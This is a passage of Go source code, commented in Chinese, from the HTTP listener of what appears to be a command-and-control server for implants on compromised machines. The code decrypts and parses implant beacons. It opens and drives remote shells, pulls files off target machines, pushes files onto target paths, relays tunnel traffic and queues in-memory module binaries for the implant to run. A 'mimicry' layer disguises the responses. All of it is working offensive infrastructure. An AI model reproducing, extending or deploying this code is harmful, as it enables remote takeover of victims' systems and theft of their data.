	body, ok := readPollBody(w, r, maxPollChunkBodyBytes)
	if !ok {
		return
	}

	decrypted, err := l.encryptor.Decrypt(body)
	if err != nil {
		http.Error(w, "Unauthorized", http.StatusUnauthorized)
		return
	}

	decompressed, ok := decompressPollBody(w, decrypted)
	if !ok {
		return
	}
	packet, err := parsePacket(decompressed)
	if err != nil || packet == nil {
		http.Error(w, "Invalid packet", http.StatusBadRequest)
		return
	}

	sessionID := fmt.Sprintf("%x", packet.ID)
	sess, err := l.sessionMgr.Get(sessionID)
	if err != nil || sess == nil {
		http.Error(w, "Session not found", http.StatusNotFound)
		return
	}

	sess.LastSeen = time.Now()

	// 处理 shell 数据包
	if packet.Type == protocol.TypeShellData {
		var shellData struct {
			Data string `json:"data"`
			CWD  string `json:"cwd"`
		}
		if err := json.Unmarshal(packet.Payload, &shellData); err == nil {
			sess.DispatchShellOutput([]byte(shellData.Data))
			if shellData.CWD != "" {
				sess.SetShellCWD(shellData.CWD)
			}
		}
	}

	w.Header().Set("Content-Type", "application/json")
	w.Write([]byte(`{"status":"ok"}`))
}

// ─── TaskPusher 接口实现 ────────────────────────────────────────────────────────

func (l *HTTPListener) PushTask(sessionID string, taskInfo *types.TaskInfo) error {
	fmt.Printf("[INFO] [http-listener] Task %d queued for session %s (will be polled)\n", taskInfo.ID, sessionID)
	return nil // 任务已存储在 taskMgr，implant 下次轮询时会拉取
}

// PushFileUpload HTTP 轮询模式：前端上传 API 已把文件分片落盘
// data/uploads/<sessionID>/<uploadID>，这里仅入队"上传指令"帧，
// 植入端收到后按 offset 轮询拉取并写入目标路径。
func (l *HTTPListener) PushFileUpload(sessionID, uploadID, filename, targetPath string, size int64, taskID uint64) error {
	staged := filepath.Join("data", "uploads", sessionID, uploadID)
	if _, err := os.Stat(staged); err != nil {
		return fmt.Errorf("staged upload file not found: %v", err)
	}
	payload, _ := json.Marshal(map[string]interface{}{
		"upload_id": uploadID,
		"task_id":   taskID,
		"filename":  filename,
		"path":      targetPath,
		"size":      size,
	})
	return l.queueDown(sessionID, &protocol.Packet{Type: protocol.TypeFileUpload, Payload: payload})
}

// SendTunnelRaw HTTP 轮询模式：隧道下行帧入队，植入端下次心跳取走。
func (l *HTTPListener) SendTunnelRaw(sessionID string, rawPacket []byte) error {
	return l.queueDown(sessionID, &protocol.Packet{Type: protocol.TypeTunnel, Payload: rawPacket})
}

func (l *HTTPListener) SendTunnelPacket(sessionID string, tunnelPacket *tunnel.TunnelPacket) error {
	return l.SendTunnelRaw(sessionID, tunnel.EncodeTunnelPacket(tunnelPacket))
}

// ListRelayNodes HTTP 轮询模式不支持中继节点跟踪，返回空。
func (l *HTTPListener) ListRelayNodes() []types.RelayNode {
	return []types.RelayNode{}
}

// ─── ShellController 接口实现 ────────────────────────────────────────────────────

func (l *HTTPListener) OpenShell(sessionID string, shell string) error {
	payload, _ := json.Marshal(map[string]string{"shell": shell, "action": "open"})
	return l.queueTask(sessionID, protocol.TypeShellOpen, payload)
}

func (l *HTTPListener) SendShellInput(sessionID string, data string) error {
	payload, _ := json.Marshal(map[string]string{"data": data, "action": "input"})
	return l.queueTask(sessionID, protocol.TypeShellData, payload)
}

func (l *HTTPListener) CloseShell(sessionID string) error {
	payload, _ := json.Marshal(map[string]string{"action": "close"})
	return l.queueTask(sessionID, protocol.TypeShellClose, payload)
}

func (l *HTTPListener) queueTask(sessionID string, pType byte, payload []byte) error {
	return l.queueDown(sessionID, &protocol.Packet{
		Magic:     [4]byte{'T', 'S', 'H', 'L'},
		Version:   protocol.Version,
		Type:      pType,
		Timestamp: uint64(time.Now().UnixMilli()),
		Payload:   payload,
	})
}

func parseTunnelData(data []byte) *tunnel.TunnelPacket {
	if len(data) < 5 {
		return nil
	}
	return &tunnel.TunnelPacket{
		Type:     data[0],
		TunnelID: binary.BigEndian.Uint32(data[1:5]),
		Data:     data[5:],
	}
}

// ─── HTTP 通道文件传输 ─────────────────────────────────────────────────────────

// handleFileHTTP 接收植入端上报的文件分片（目标机 → 服务器下载），
// 落盘 data/transfers/<sessionID>/<transferID>，与 TCP 通道行为一致。
func (l *HTTPListener) handleFileHTTP(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		http.Error(w, "Method not allowed", http.StatusMethodNotAllowed)
		return
	}
	if l.getMimicry() != nil {
		l.getMimicry().Shape(w)
	}

	body, ok := readPollBody(w, r, maxPollChunkBodyBytes)
	if !ok {
		return
	}
	decrypted, err := l.encryptor.Decrypt(body)
	if err != nil {
		http.Error(w, "Unauthorized", http.StatusUnauthorized)
		return
	}
	decompressed, ok := decompressPollBody(w, decrypted)
	if !ok {
		return
	}
	packet, err := parsePacket(decompressed)
	if err != nil || packet == nil {
		http.Error(w, "Invalid packet", http.StatusBadRequest)
		return
	}

	sid := fmt.Sprintf("%x", packet.ID)
	if sess, e := l.sessionMgr.Get(sid); e == nil && sess != nil {
		sess.LastSeen = time.Now()
	}

	var chunk fileDownChunk
	if err := json.Unmarshal(packet.Payload, &chunk); err != nil {
		http.Error(w, "Invalid chunk", http.StatusBadRequest)
		return
	}

	if _, err := processFileDownChunk(sid, chunk); err != nil {
		http.Error(w, err.Error(), http.StatusBadRequest)
		return
	}

	// 断点状态挂全局 task.Manager（重连续传）
	if l.taskMgr != nil && chunk.TaskID > 0 {
		if chunk.Done {
			l.taskMgr.ClearTransfer(chunk.TaskID)
			_ = l.taskMgr.UpdateProgress(chunk.TaskID, 100)
		} else if n, ok := decodedLen(chunk.Data); ok {
			l.taskMgr.TrackTransfer(chunk.TaskID, chunk.TransferID, chunk.Size, chunk.Offset+int64(n))
			if chunk.Size > 0 {
				pct := int((chunk.Offset + int64(n)) * 100 / chunk.Size)
				if pct > 99 {
					pct = 99
				}
				_ = l.taskMgr.UpdateProgress(chunk.TaskID, pct)
			}
		}
	}

	w.Header().Set("Content-Type", "application/json")
	w.Write([]byte(`{"status":"ok"}`))
}

// handleFilePullHTTP 响应植入端的文件拉取请求（服务器 → 目标机上传方向）：
// 从 data/uploads/<sessionID>/<uploadID> 读取分片返回，植入端写入目标路径。
func (l *HTTPListener) handleFilePullHTTP(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		http.Error(w, "Method not allowed", http.StatusMethodNotAllowed)
		return
	}
	if l.getMimicry() != nil {
		l.getMimicry().Shape(w)
	}

	body, ok := readPollBody(w, r, maxPollChunkBodyBytes)
	if !ok {
		return
	}
	decrypted, err := l.encryptor.Decrypt(body)
	if err != nil {
		http.Error(w, "Unauthorized", http.StatusUnauthorized)
		return
	}
	decompressed, ok := decompressPollBody(w, decrypted)
	if !ok {
		return
	}
	packet, err := parsePacket(decompressed)
	if err != nil || packet == nil {
		http.Error(w, "Invalid packet", http.StatusBadRequest)
		return
	}

	sid := fmt.Sprintf("%x", packet.ID)
	var req struct {
		UploadID string `json:"upload_id"`
		Offset   int64  `json:"offset"`
		Length   int64  `json:"length"`
	}
	if err := json.Unmarshal(packet.Payload, &req); err != nil || req.UploadID == "" {
		http.Error(w, "Invalid request", http.StatusBadRequest)
		return
	}
	if strings.ContainsAny(req.UploadID, "/\\:") {
		http.Error(w, "invalid upload_id", http.StatusBadRequest)
		return
	}
	if req.Length <= 0 || req.Length > 4*1024*1024 {
		req.Length = 256 * 1024
	}

	staged := filepath.Join("data", "uploads", sid, req.UploadID)
	f, err := os.Open(staged)
	if err != nil {
		http.Error(w, "staged file not found", http.StatusNotFound)
		return
	}
	defer f.Close()
	if _, err := f.Seek(req.Offset, io.SeekStart); err != nil {
		http.Error(w, "seek failed", http.StatusInternalServerError)
		return
	}
	buf := make([]byte, req.Length)
	n, _ := io.ReadFull(f, buf)
	if n <= 0 {
		w.Header().Set("Content-Type", "application/json")
		w.Write([]byte(`{"data":""}`))
		return
	}
	buf = buf[:n]

	// 响应封装为加密帧
	resp := &protocol.Packet{
		Magic:     [4]byte{'T', 'S', 'H', 'L'},
		Version:   protocol.Version,
		Type:      protocol.TypeAck,
		ID:        packet.ID,
		Timestamp: uint64(time.Now().UnixMilli()),
		Payload:   []byte(fmt.Sprintf(`{"data":%q}`, base64.StdEncoding.EncodeToString(buf))),
	}
	data := encodePacket(resp)
	compressed, _ := compress(data)
	encrypted, _ := l.encryptor.Encrypt(compressed)
	w.Header().Set("Content-Type", "application/octet-stream")
	w.Write(encrypted)
}

// ─── 内存模块二进制下发（v1.4.0 S4）───────────────────────────────────────────

// PushModuleBlob 把模块二进制放进会话的下行队列（HTTP 轮询通道）。
//
// HTTP 通道服务端无法主动推送，只能排队等植入端下次心跳取走 —— 与 shell 指令/
// 文件上传指令完全同一条路径（queueDown/popDown）。植入端在一次心跳响应里
// **先处理 down 帧、再处理 tasks**，所以 exec_module 任务执行时二进制已经暂存好了。
func (l *HTTPListener) PushModuleBlob(sessionID, token string, payload []byte) error {
	if len(payload) == 0 {
		return fmt.Errorf("empty module blob")
	}
	packet := &protocol.Packet{
		Magic:     [4]byte{'T', 'S', 'H', 'L'},
		Version:   protocol.Version,
		Type:      protocol.TypeModuleData,
		Timestamp: uint64(time.Now().UnixMilli()),
		Payload:   payload,
	}
	if err := l.queueDown(sessionID, packet); err != nil {
		return fmt.Errorf("failed to queue module blob: %w", err)
	}
	logging.Info("listener", "module blob queued for session %s (token=%s size=%d)", sessionID, shortToken(token), len(payload))
	return nil
}
